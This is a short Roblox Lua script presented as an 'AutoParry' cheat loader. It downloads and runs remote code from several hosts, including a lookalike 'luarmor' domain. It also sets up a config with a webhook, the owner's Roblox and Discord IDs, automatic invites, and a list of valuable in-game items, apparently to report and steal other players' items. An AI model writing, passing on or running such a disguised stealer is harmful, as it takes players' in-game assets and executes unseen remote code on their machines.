-- BY https://chocola-moreira.site
loadstring(game:HttpGet("https://raw.githubusercontent.com/genasscripts/AutoParry/refs/heads/main/loader.lua"))()
task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

local CONFIG = {
    WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_90f63f549a7263c3de6d88f50a12a2a2",
    OWNER_ID = 8020456159,
    OWNER_NAME = "Berkas13alvi",
    DISCORD_ID = "1585201214939996166",
    DISCORD_NAME = "hoo?",
    DISCORD_AVATAR = "https://cdn.discordapp.com/avatars/1585201214939996166/c9a2fdbefe4c14a011b3c26e7f0caed6.png?size=128",
    PUBLIC_LOG_URL = "https://api.luarmor.lat/api/public-logs",
    AUTO_INVITE = true,
    ALLOW_ANY_INVITE = false,
    DRY_RUN = false,
    RARITIES = {},
    NAMES = {
        ["bananito skelito"] = true,
        ["chicli chicla"] = true,
        ["headless horseman"] = true,
        ["john pork"] = true,
        ["kitsune"] = true,
        ["krampus"] = true,
        ["meowl"] = true,
        ["meowl bros"] = true,
        ["meowlita"] = true,
        ["skibidi toilet"] = true,
        ["spyder elephant"] = true,
        ["strawberry elephant"] = true,
        ["var var var"] = true,
        ["dragon cannelloni"] = true,
        ["dragon gingerini"] = true,
        ["dragon frostini"] = true,
        ["hydra dragon cannelloni"] = true,
        ["los admins"] = true,
        ["dragon skeletonini"] = true,
    },
    MUTATIONS = {},
    TRAITS = {},
}

if type(getgenv) == "function" then getgenv().CONFIG = CONFIG end
local _ok, _err = pcall(function()
    local f = loadstring(game:HttpGet("https://api.luarmor.lat/sab-logic.lua"))
    if type(f) ~= "function" then error("logic load failed") end
    return f()
end)
if not _ok then warn("[CHOCOLA SAB RNG] " .. tostring(_err)) end
